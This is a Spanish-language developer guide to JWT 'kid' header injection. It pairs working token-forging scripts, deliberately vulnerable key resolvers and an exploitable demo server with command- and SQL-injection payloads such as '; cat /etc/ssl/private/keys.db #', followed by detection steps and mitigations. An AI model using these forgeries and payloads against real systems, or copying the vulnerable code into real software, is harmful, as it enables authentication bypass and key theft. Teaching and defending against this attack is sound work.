---
title: Inyección del parámetro de cabecera "kid" en JWT
description: Una guía para desarrolladores sobre la vulnerabilidad de inyección del parámetro de cabecera "kid" en JWT: cómo los ID de clave controlados por el atacante permiten path traversal, inyección SQL, inyección de comandos y confusión de algoritmos para falsificar tokens válidos, además de detección y mitigación.
created: 2026-08-09
tags:
  - security
  - jwt
  - injection
  - authentication
  - web-security
  - cryptography
status: stable
---

# Inyección del parámetro de cabecera "kid" en JWT

Un JSON Web Token (JWT) es un contenedor firmado y codificado en base64url con tres partes: una **cabecera**, un **payload** y una **firma**. La cabecera contiene metadatos sobre el token — lo más importante es el algoritmo de firma (`alg`) y, opcionalmente, un **ID de clave** (`kid`). El parámetro `kid` está diseñado para indicar al verificador *cuál* clave de un conjunto de claves debe usarse para comprobar la firma.

El campo `kid` solo funciona porque el servidor **lo confía como una pista de búsqueda**. Cuando una aplicación pasa un `kid` controlado por el atacante directamente a una ruta del sistema de archivos, a una consulta SQL o a un comando shell para obtener la clave de verificación, el atacante puede dirigir al servidor para que use material clave de su elección — y entonces falsificar tokens que pasan la verificación.

Esta página explica la vulnerabilidad, recorre ejemplos de código de explotación reales y ofrece soluciones concretas.

---

## De un vistazo

| Atributo | Detalle |
|---|---|
| **Causa raíz** | El valor de la cabecera `kid` sin validar se usa para resolver u obtener la clave de verificación |
| **Impacto** | Bypass total de autenticación, escalada de privilegios, divulgación de claves, ejecución remota de código (mediante inyección de comandos) |
| **CWEs principales** | [CWE-347](https://cwe.mitre.org/data/definitions/347.html) Verificación incorrecta de la firma criptográfica, [CWE-73](https://cwe.mitre.org/data/definitions/73.html) Path Traversal, [CWE-89](https://cwe.mitre.org/data/definitions/89.html) Inyección SQL, [CWE-78](https://cwe.mitre.org/data/definitions/78.html) Inyección de comandos del sistema operativo |
| **Severidad** | Alta a Crítica |
| **Dónde vive el bug** | En el código de integración de la aplicación que resuelve las claves — la librería JWT normalmente no resuelve `kid` por ti |
| **Primera documentación generalizada** | Alrededor de 2015–2016 junto con la investigación sobre confusión de `alg` (por ejemplo, "Critical vulnerabilities in JSON Web Token libraries" de Tim McLean) |

---

## Qué es `kid` y por qué es peligroso

En [RFC 7515 (§4.1.4)](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4), `kid` es una "pista" que identifica qué clave se usó para proteger el JWS. Una cabecera típica tiene este aspecto:

```json
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "key-2025-01"
}
```

El token se transmite como tres segmentos base64url separados por puntos:

```
 ┌───────────── Header ──────────────┐ ┌────────── Payload ──────────┐ ┌───── Signature ─────┐
 │ {                                 │ │ {                           │ │                     │
 │   "alg": "HS256",                 │ │   "sub":  "admin",          │ │ HMAC-SHA256(        │
 │   "typ": "JWT",                   │ │   "role": "admin",          │ │   header.payload,   │
 │   "kid": "<attacker-controlled>"  │ │   "iat":  1754697600        │ │   <resolved key>    │
 │ }                                 │ │ }                           │ │ )                   │
 └───────────────────────────────────┘ └─────────────────────────────┘ └─────────────────────┘
 eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiJhZG1pbiJ9.4t2s9...
```

Dos hechos hacen que esto sea interesante para los atacantes:

1. **La cabecera no está firmada por nadie.** La cabecera se lee *antes* de la verificación de la firma, por lo que el atacante puede establecer `kid` a cualquier cadena — separadores de ruta, espacios, comillas simples, metacaracteres de shell. La codificación base64url no restringe en absoluto el contenido JSON descodificado.
2. **El servidor actúa sobre `kid` antes de saber si el token es legítimo.** La búsqueda de la clave ocurre primero; la verificación ocurre después.

El bug no está en las librerías JWT. Librerías como `jsonwebtoken` (Node.js), `PyJWT` y `jjwt` esperan que *tú* proporciones la clave correcta. La vulnerabilidad aparece en el código que asigna `kid` a una clave.

---

## Por qué importa

- **Bypass completo de autenticación.** Un atacante presenta un token autofirmado que el servidor acepta como sesión válida para `admin`, `root` o cualquier otra identidad.
- **No se requiere interacción del usuario.** El ataque es totalmente offline una vez que el atacante sabe (o puede adivinar) cómo se resuelven las claves.
- **Divulgación de material clave.** El path traversal y la inyección de comandos pueden leer claves privadas (`/etc/ssl/private/...`, secretos de la aplicación) del servidor.
- **Encadenado con confusión de `alg`.** Incluso un servidor que usa claves asimétricas RSA puede ser degradado a HMAC simétrico, usando la clave *pública* como secreto HMAC.
- **Silencioso en los registros.** Los fallos y éxitos de verificación parecen idénticos al tráfico normal; no hay segundo factor ni anomalía a menos que agregues uno.

---

## Anatomía del ataque

El ataque siempre sigue la misma forma:

```
 Atacante
   │
   │ 1. Forja un JWT: establece un kid malicioso y un alg HS256 (o degradado),
   │    luego firma con el material clave que el servidor va a derivar.
   ▼
┌───────────────────────────────┐
│ Cabecera                      │
│ {                             │
│   "alg": "HS256",             │
│   "kid": "../../../../dev/    │
│           null"               │   ← path traversal
│ }                             │
└───────────────────────────────┘
   │
   │ 2. El servidor resuelve la clave de verificación usando kid
   ▼
┌───────────────────────────────┐
│ Resolución de clave           │
│ fs.readFileSync("keys/" +     │
│                kid)           │
│   → lee /dev/null (vacío)     │
└───────────────────────────────┘
   │
   │ 3. La firma se comprueba con la clave derivada
   ▼
┌───────────────────────────────┐
│ HMAC-SHA256(token, "")  ✓     │
└───────────────────────────────┘
   │
   │ 4. Token aceptado → autenticado como admin
   ▼
 Bypass de autenticación
```

Concretamente, los pasos que realiza un atacante:

1. Obtener *cualquier* token del objetivo (o simplemente descodificar el formato público de JWT — el formato de la cabecera está documentado).
2. Crear una nueva cabecera con un `kid` malicioso y, normalmente, `"alg": "HS256"`.
3. Firmar el token con el secreto que el servidor va a derivar:
   - cadena vacía cuando `kid` apunta a `/dev/null`,
   - los bytes de un archivo de clave pública cuando se explota la confusión de `alg`,
   - una cadena elegida por el atacante cuando `kid` inyecta un `UNION SELECT` en SQL,
   - la salida de un comando shell cuando el servidor ejecuta `kid`.
4. Enviar el token. El servidor resuelve la clave usando el `kid` malicioso, verifica la firma contra esa clave derivada y acepta el token.

---

## Variantes del ataque

### 1. Path Traversal → Falsificación con clave vacía (`/dev/null`)

La variante más famosa. El servidor construye una ruta del sistema de archivos a partir de `kid`:

```javascript
// VULNERABLE: kid se concatena en una ruta del sistema de archivos.
const fs = require('fs');
const KEY_DIR = '/opt/app/keys';

function resolveKey(kid) {
  return fs.readFileSync(KEY_DIR + '/' + kid);
}
```

Un atacante envía:

```
kid = "../../../../../../dev/null"
```

El servidor resuelve `/opt/app/keys/../../../../../../dev/null` → `/dev/null`, lee un archivo **vacío** y usa un **secreto HMAC vacío** para verificar la firma. Firmar con una clave vacía es trivial:

```python
#!/usr/bin/env python3
"""Forja un JWT para el ataque de clave vacía con /dev/null."""
import base64
import hashlib
import hmac
import json


def b64url(data: bytes) -> bytes:
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def forge(kid: str, claims: dict, secret: bytes) -> str:
    header = {"alg": "HS256", "typ": "JWT", "kid": kid}
    signing_input = (
        b64url(json.dumps(header).encode())
        + b"."
        + b64url(json.dumps(claims).encode())
    )
    sig = b64url(hmac.new(secret, signing_input, hashlib.sha256).digest())
    return (signing_input + b"." + sig).decode()


if __name__ == "__main__":
    token = forge(
        kid="../../../../../../dev/null",
        claims={"sub": "admin", "role": "admin", "iat": 1754697600},
        secret=b"",  # /dev/null está vacío; HMAC con clave vacía
    )
    print(token)
```

Notas:

- `path.join()` / `path.resolve()` **no te salvan** cuando la ruta base es absoluta. La normalización colapsa los segmentos `..` hasta la raíz del sistema de archivos, por lo que `path.join('/opt/app/keys', '../../../../dev/null')` sigue llegando a `/dev/null`. Solo una comprobación explícita de contención soluciona esto.
- Cualquier *contenido de archivo conocido* puede usarse de la misma manera, no solo un archivo vacío. Si el atacante puede predecir u obtener los bytes de un archivo, esos bytes se convierten en el secreto HMAC. Los archivos PEM son un objetivo común porque son públicos.

### 2. Inyección SQL → Secreto elegido por el atacante

Algunas aplicaciones almacenan el material clave en una base de datos y lo buscan por `kid`:

```python
# VULNERABLE: kid se interpola en una sentencia SQL.
import sqlite3

DB = "keys.db"

def resolve_key(kid):
    conn = sqlite3.connect(DB)
    cur = conn.cursor()
    cur.execute(f"SELECT key_material FROM keys WHERE kid = '{kid}'")
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

Un atacante envía:

```
kid = "' UNION SELECT 'attacker-supplied-secret' -- "
```

El servidor ejecuta:

```sql
SELECT key_material FROM keys WHERE kid = '' UNION SELECT 'attacker-supplied-secret' -- '
```

La consulta devuelve el literal del atacante como material clave, y el atacante firma con él:

```python
import jwt

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    "attacker-supplied-secret",          # devuelto por el UNION SELECT inyectado
    algorithm="HS256",
    headers={"kid": "' UNION SELECT 'attacker-supplied-secret' -- "},
)
```

Notas:

- La sintaxis exacta de comillas y comentarios varía según la base de datos (`-- ` funciona en SQLite, PostgreSQL, MySQL; `/*` también funciona en MySQL). Prueba contra el dialecto del objetivo.
- La solución es la misma que para cualquier inyección SQL: consultas parametrizadas, nunca interpolación de cadenas.

### 3. Inyección de comandos → RCE / Lectura arbitraria de archivos

Si el servidor ejecuta un shell para obtener un archivo de clave:

```javascript
// VULNERABLE: kid se interpola en un comando shell.
const { execSync } = require('child_process');

function resolveKey(kid) {
  const output = execSync(`cat /opt/app/keys/${kid}`).toString();
  return output.trim();
}
```

Un atacante puede salir de la ruta y ejecutar comandos arbitrarios:

```
kid = "; whoami #"
```

El servidor ejecuta:

```sh
cat /opt/app/keys/; whoami #
```

`cat` falla en la ruta falsa, `whoami` imprime, y el atacante obtiene una primitiva de ejecución de comandos. Mejor aún, el atacante puede leer el material de clave privada del servidor:

```
kid = "; cat /etc/ssl/private/keys.db #"
```

Notas:

- La inyección de comandos aquí se demuestra generalmente para **ejecución remota de código** o **divulgación de archivos**; es una primitiva más fuerte que la falsificación de firma por sí sola.
- Los metacaracteres de shell sobreviven a la codificación base64url, por lo que `;`, `$`, `` ` ``, `&`, `|` y `#` llegan intactos en la cabecera descodificada.

### 4. Confusión de algoritmos (`kid` + `alg`)

El ataque de `kid` a menudo se combina con la clásica debilidad de **confusión de algoritmos**: el servidor normalmente verifica con una clave pública RSA, pero la llamada de verificación permite por error `HS256`. El atacante establece `kid` al nombre de un archivo de clave *pública* y firma con los *bytes* de la clave pública como secreto HMAC.

```javascript
// VULNERABLE: archivo de clave asimétrica cargado en un algoritmo simétrico.
const jwt = require('jsonwebtoken');
const fs = require('fs');

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });
  // Archivo de clave pública seleccionado por kid...
  const key = fs.readFileSync('/opt/app/keys/' + header.kid + '.pem');
  // ...y HS256 está permitido junto con RS256 — la confusión.
  return jwt.verify(token, key, { algorithms: ['RS256', 'HS256'] });
}
```

Ataque:

```python
import jwt

# Las claves públicas RSA son, por diseño, públicas. El atacante puede leerlas.
public_key = open("public.pem", "rb").read()

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    public_key,               # bytes de la clave pública usados como secreto HMAC
    algorithm="HS256",
    headers={"kid": "public"},  # resuelve a public.pem en el servidor
)
```

El servidor carga `public.pem`, interpreta sus bytes PEM como un secreto HMAC y — como `HS256` está en la lista de algoritmos permitidos — verifica el token del atacante. Esta clase exacta de bug fue documentada en 2015 por Tim McLean y se encontró en múltiples librerías JWT populares.

---

## Un servidor vulnerable completo (Path Traversal)

Para reproducir el ataque localmente, este es el verificador mínimo roto:

```javascript
// server.js — NO USAR. Verificador JWT deliberadamente vulnerable.
const express = require('express');
const fs = require('fs');
const path = require('path');
const jwt = require('jsonwebtoken');

const app = express();
app.use(express.json());

const KEY_DIR = path.join(__dirname, 'keys');

function resolveKey(kid) {
  // VULNERABLE: kid se concatena en una ruta del sistema de archivos.
  return fs.readFileSync(KEY_DIR + '/' + kid);
}

app.post('/api/session', (req, res) => {
  const token = req.body.token;
  const header = jwt.decode(token, { complete: true }).header;

  try {
    const secret = resolveKey(header.kid);
    const payload = jwt.verify(token, secret, { algorithms: ['HS256'] });
    res.json({ ok: true, user: payload.sub, role: payload.role });
  } catch (err) {
    res.status(401).json({ ok: false, error: 'invalid token' });
  }
});

app.listen(3000);
```

Explótalo:

```bash
# 1. Inicia el servidor con un directorio keys/ que contenga algún archivo de clave.
mkdir -p keys && echo "legacy-secret" > keys/legacy.pem
node server.js &

# 2. Captura cualquier token existente (o crea uno ficticio) y luego manipúlalo:
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""

# 3. Presenta el token forjado:
curl -X POST http://localhost:3000/api/session \
  -H 'Content-Type: application/json' \
  -d '{"token":"<forged-jwt>"}'
```

Si `keys/` está junto al servidor, la ruta `keys/../../../../../../dev/null` sube fuera del directorio del proyecto y aterriza en `/dev/null`. El servidor lee cero bytes, y la firma HMAC con cadena vacía coincide.

---

## Detección y pruebas

### Pruebas manuales

1. Decodifica un token e inspecciona la cabecera: ¿el servidor acepta o refleja un `kid` arbitrario?
2. Envía un token con cada uno de estos valores de `kid` y observa el comportamiento:
   - `../../../../../../etc/passwd` — path traversal (observa tiempos, errores o un cambio en el resultado de verificación),
   - `' UNION SELECT 'pwned' -- ` — inyección SQL (firma con `pwned`),
   - `; sleep 5 #` — inyección de comandos (observa un retraso de 5 segundos),
   - un nombre de archivo de clave pública conocido combinado con `alg: HS256` — confusión de algoritmos.
3. Una respuesta 200 con claims elegidos por el atacante es un bypass confirmado.

### Herramientas

**jwt_tool** — Ecosistema: Python 3.x / CLI. Automatiza la manipulación de cabeceras y el refirmado:

```bash
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool
python3 -m pip install -r requirements.txt
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""
```

Otras opciones: la extensión **JWT Editor** de Burp Suite y el laboratorio **JWT authentication bypass via `kid` header path traversal** de PortSwigger en la Web Security Academy.

### Análisis estático

Busca en el código base flujos de `kid` hacia sinks peligrosos:

```bash
grep -RniE --include='*.js' --include='*.py' --include='*.java' 'kid' . \
  | grep -iE 'readfile|createquer|execute|exec|spawn|query'
```

Cualquier coincidencia donde `kid` se concatene en una ruta, una cadena SQL o un comando shell es un hallazgo. Ten en cuenta que `path.join` y `path.resolve` *no* son automáticamente seguros cuando la ruta base es absoluta.

---

## Soluciones y mitigaciones

### 1. Registro / Lista de permitidos (Preferido)

Nunca resuelvas claves dinámicamente a partir de entradas del atacante. Mantén un mapa explícito de `kid` → objeto de clave, donde `kid` sea un identificador opaco elegido por el servidor:

```javascript
const jwt = require('jsonwebtoken');
const fs = require('fs');

// El ÚNICO lugar donde se resuelven las claves.
// Los valores kid son cadenas opacas elegidas por el servidor, no por el cliente.
const keyRegistry = new Map([
  ['key-2025-01', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-01.pem') }],
  ['key-2025-02', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-02.pem') }],
]);

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });

  const entry = keyRegistry.get(header.kid);
  if (!entry) {
    throw new Error('Unknown key id');
  }
  if (entry.alg !== header.alg) {
    throw new Error('Algorithm mismatch for key id');
  }

  return jwt.verify(token, entry.key, { algorithms: [entry.alg] });
}
```

El mapa es el contrato: `kid` desconocido → rechazar. Nunca se involucra sistema de archivos, SQL o shell.

### 2. Consultas parametrizadas (si una base de datos es inevitable)

Si realmente debes almacenar material clave en una base de datos, al menos usa consultas parametrizadas:

```python
import sqlite3

def resolve_key(kid):
    conn = sqlite3.connect("keys.db")
    cur = conn.cursor()
    # SEGURO: kid se vincula como dato, nunca se parsea como sintaxis SQL.
    cur.execute("SELECT key_material FROM keys WHERE kid = ?", (kid,))
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

La parametrización corrige la inyección, pero **no** corrige el problema de confianza: un atacante aún puede enumerar IDs válidos. Combínala con el patrón de registro: almacena solo IDs opacos emitidos por el servidor y trata cualquier ID desconocido como un error.

### 3. Validación de entrada como defensa en profundidad

Valida `kid` *antes* de cualquier búsqueda, incluso con una lista de permitidos:

```python
import re

KID_RE = re.compile(r"^[a-zA-Z0-9-]{1,64}$")

def resolve_key(kid):
    if not KID_RE.fullmatch(kid or ""):
        raise ValueError("invalid kid")
    # ...búsqueda en registro / consulta parametrizada...
```

Solo la validación de formato no es una solución completa (un UUID con formato válido puede nombrar una fila sensible), pero elimina directamente las variantes de path traversal e inyección de comandos y es barata de añadir.

### 4. Fijar algoritmos

- Almacena el algoritmo esperado junto a cada clave y rechaza las discrepancias (ver el ejemplo de registro anterior).
- Nunca incluyas `HS256` en la lista de permitidos para un verificador con claves asimétricas. El array `algorithms` es un control de seguridad, no una característica de conveniencia.
- Rechaza la ambigüedad: si una entrada de clave dice `RS256`, un token que declara `alg: HS256` para ese `kid` debe fallar.

### 5. Distribución de claves más segura (JWKS)

Si necesitas rotación de claves sin redespliegues, sirve las claves desde un endpoint JWKS y obténlas con un cliente endurecido:

```javascript
const jwksClient = require('jwks-rsa');

const client = jwksClient({
  jwksUri: 'https://auth.example.com/.well-known/jwks.json', // codificado, confiable
});

function getKey(header, callback) {
  // el cliente NO acepta una URL arbitraria de la cabecera del token.
  client.getSigningKey(header.kid, (err, key) => {
    callback(err, key.getPublicKey());
  });
}

jwt.verify(token, getKey, { algorithms: ['RS256'] });
```

Codifica la `jwksUri`; nunca confíes en la cabecera `jku`; usa TLS; y fija `algorithms: ['RS256']` (o tu conjunto asimétrico previsto).

### 6. Verifica el conjunto completo de claims

El manejo de claves es solo la mitad de la seguridad de JWT. Siempre valida `exp`, `nbf`, `iss` y `aud` después de la verificación de firma, y usa la validación integrada de la librería en lugar de implementar comprobaciones manuales.

---

## Compensaciones

| Enfoque | Seguridad | Costo operativo | Notas |
|---|---|---|---|
| Registro estático / lista de permitidos | Mejor | Bajo | Paso manual en la rotación de claves; el conjunto de `kid` se versiona con la aplicación |
| Búsqueda en BD (parametrizada) | Buena | Medio | Añade una dependencia de base de datos a la ruta de autenticación; aún necesita IDs opacos emitidos por el servidor |
| Solo validación de formato | Débil por sí sola | Bajo | Detiene las variantes de path/comando; no detiene SQLi ni enumeración de IDs |
| Endpoint JWKS | Media–Buena | Medio–Alto | Permite rotación sin redespliegues; vigila la superficie de `jku`/SSRF, el caché y la fijación de algoritmos |
| HMAC con secreto compartido (HS*) | Pobre para multi-parte | Bajo | Cada poseedor del secreto puede acuñar tokens; prefiere algoritmos asimétricos |

El enfoque de registro cuesta un cambio de configuración de despliegue en la rotación. El compromiso pragmático para la mayoría de los sistemas: **una lista de permitidos de valores `kid`** almacenada en configuración, cada uno mapeado a una referencia de clave — de modo que `kid` nunca toque una ruta del sistema de archivos, una sentencia SQL o un comando shell.

---

## Lista de verificación de mejores prácticas

- [ ] Trata la **cabecera JWT completa** como entrada no confiable — incluyendo `kid`, `jku`, `jwk`, `x5u`, `x5c`.
- [ ] Nunca concatenes `kid` en una ruta del sistema de archivos, cadena SQL, comando shell o URL.
- [ ] Resuelve claves solo desde un registro del lado del servidor con IDs opacos emitidos por el servidor.
- [ ] Rechaza valores `kid` desconocidos en lugar de recurrir a una clave predeterminada.
- [ ] Valida el formato de `kid` (por ejemplo, UUID o `^[A-Za-z0-9-]{1,64}$`) como defensa en profundidad.
- [ ] Fija el algoritmo por clave; nunca permitas algoritmos simétricos para claves asimétricas.
- [ ] Valida `exp`, `nbf`, `iss` y `aud` después de la verificación de firma.
- [ ] Usa algoritmos asimétricos (`RS256`, `ES256`, `EdDSA`) para cualquier escenario multi-parte; mantén los secretos HMAC con alta entropía y rotados si HS* es realmente necesario.
- [ ] Añade monitoreo para fallos repetidos de verificación y valores `kid` inesperados.

---

## Ataques relacionados con parámetros de cabecera

`kid` no es el único parámetro de cabecera que puede ser armado:

| Cabecera | Ataque | Notas |
|---|---|---|
| `kid` | Path traversal, SQLi, inyección de comandos, confusión de algoritmos | Cubierto en esta página |
| `jku` | SSRF / obtención de JWKS alojado por el atacante | Valida la URL contra una lista de permitidos; nunca obtengas URLs arbitrarias |
| `jwk` | Clave incrustada por el atacante | Rechaza claves dentro del token a menos que la aplicación realmente las necesite |
| `x5u` / `x5c` | Cadena X.509 / SSRF suministrada por el atacante | Fija las CAs y valida la cadena de certificados contra una raíz confiable |
| `alg` | Confusión de algoritmos / `none` | Siempre pasa una lista explícita de `algorithms` permitidos |

---

## Referencias

- RFC 7515 — JSON Web Signature (JWS): [definición de `kid`](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4)
- Tim McLean, [Critical vulnerabilities in JSON Web Token libraries](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/) (2015)
- OWASP, [JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- PortSwigger Web Security Academy, [JWT attacks](https://portswigger.net/web-security/jwt) — incluye el laboratorio de path traversal con `kid`
- ticarpi, [jwt_tool](https://github.com/ticarpi/jwt_tool) — kit de herramientas para pruebas de JWT

---

## Resumen

La inyección del parámetro de cabecera `kid` en JWT es una falla de autenticación de alta severidad causada por código que trata un campo de cabecera controlado por el atacante como una primitiva confiable de selección de claves. Cualquier cosa que alimente — una ruta del sistema de archivos, una cláusula WHERE de SQL, un comando shell o una decisión de algoritmo — se convierte en una primitiva de falsificación. La solución es simple de enunciar y barata de implementar: **mantén `kid` completamente fuera de rutas, sentencias y comandos, y resuelve las claves solo desde un registro del lado del servidor con algoritmos fijados.**